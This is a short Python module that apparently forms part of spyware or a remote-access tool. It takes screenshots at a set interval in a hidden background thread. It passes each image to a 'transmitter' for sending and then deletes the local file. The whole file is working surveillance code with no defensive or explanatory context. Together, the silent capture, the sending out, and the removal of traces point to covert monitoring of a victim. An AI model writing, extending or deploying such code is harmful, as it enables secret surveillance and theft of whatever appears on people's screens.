import time
import os
import threading
from mss import mss
from transmitter import send_file
from config import SCREENSHOT_INTERVAL

def capture_screenshot():
    """Captures a screenshot and saves it to a temporary file."""
    timestamp = int(time.time())
    file_path = f"screenshot_{timestamp}.png"
    
    with mss() as sct:
        sct.shot(output=file_path)
    
    return file_path

def screenshot_loop():
    while True:
        try:
            file_path = capture_screenshot()
            send_file(file_path, description=f"Screenshot captured at `{time.ctime()}`")
            # Clean up after sending
            if os.path.exists(file_path):
                os.remove(file_path)
        except Exception as e:
            print(f"[-] Screenshot error: {e}")
        
        time.sleep(SCREENSHOT_INTERVAL)

def start_screenshotter():
    thread = threading.Thread(target=screenshot_loop, daemon=True)
    thread.start()
